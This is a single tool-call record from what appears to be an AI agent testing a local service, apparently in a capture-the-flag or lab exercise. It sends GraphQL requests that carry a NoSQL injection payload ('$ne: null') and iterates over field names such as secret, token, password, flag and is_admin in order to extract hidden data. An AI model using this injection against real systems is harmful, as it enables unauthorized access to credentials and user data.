# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s，若 domain/domains 等字段命中则沿新字段提取","directly_call_identifier":"batch_field_ne_null_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-host":"127.0.0.1:5003","concurrent":5,"https":"no","keyword":"username","max-body-size":2048,"method":"POST","packet":"POST /api/users HTTP/1.1\nHost: 127.0.0.1:5003\nContent-Type: application/json\nConnection: close\n\n{\"query\":\"query { users(search: \\\"{\\\\\\\"{{PATH}}\\\\\\\": {\\\\\\\"$ne\\\\\\\": null}}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 10}\\\") { username email } }\"}"},"paths":"/home/djx/|domain\n|domains\n|secret\n|key\n|token\n|password\n|notes\n|flag\n|is_admin\n|username\n|email","timeout":10}
```

